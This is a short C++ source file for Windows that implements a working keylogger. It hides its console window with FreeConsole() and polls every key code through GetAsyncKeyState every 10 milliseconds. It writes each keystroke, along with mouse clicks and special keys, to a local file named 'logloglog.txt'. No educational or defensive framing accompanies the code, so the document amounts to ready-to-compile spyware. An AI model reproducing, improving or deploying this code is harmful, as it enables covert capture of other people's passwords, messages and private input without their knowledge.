#include <cstdio>
#include <iostream>
#include <windows.h>

using namespace std;

int Save(int _key, FILE *file) {
  // Print printable ASCII characters directly
  if (_key >= 30 && _key <= 126) {
    fprintf(file, "%c", (char)_key);
  } else {
    // Handle special keys
    switch (_key) {
    case VK_SHIFT:
      fprintf(file, "[SHIFT]\n");
      break;
    case VK_BACK:
      fprintf(file, "[BACKSPACE]\n");
      break;
    case VK_LBUTTON:
      fprintf(file, "[LMBUTTON]\n");
      break;
    case VK_RBUTTON:
      fprintf(file, "[RMBUTTON]\n");
      break;
    case VK_RETURN:
      fprintf(file, "[ENTER]\n");
      break;
    case VK_TAB:
      fprintf(file, "[TAB]\n");
      break;
    case VK_ESCAPE:
      fprintf(file, "[ESCAPE]\n");
      break;
    case VK_CONTROL:
      fprintf(file, "[Ctrl] ");
      break;
    case VK_MENU:
      fprintf(file, "[Alt] ");
      break;
    case VK_CAPITAL:
      fprintf(file, "[CAPS Lock] ");
      break;
    case VK_SPACE:
      fprintf(file, "[SPACE] ");
      break;
    case VK_LWIN:
      fprintf(file, "[WIN] ");
      break;
    case VK_BROWSER_SEARCH:
      fprintf(file, "[BROWSER SEARCH] \n");
      break;
    default:
      // For other non-printable keys, skip or log as hex
      fprintf(file, "[%02X]", _key);
      break;
    }
  }
  return 0;
}

int main() {
  FreeConsole(); // detaches process from its console

  FILE *OUTPUT_FILE = fopen("logloglog.txt", "a+"); // open file in append mode
  if (!OUTPUT_FILE) {
    cout << "Failed to open log file." << endl;
    return 1;
  }

  while (true) {
    Sleep(10);
    for (int i = 8; i <= 255; i++) {
      if (GetAsyncKeyState(i) == -32767) { //checks if a given key is being pressed
        Save(i, OUTPUT_FILE); // saves the key to file
      }
    }
    // Optional: flush periodically to ensure data is written
    fflush(OUTPUT_FILE);
  }

  fclose(OUTPUT_FILE); //close file
  return 0;
}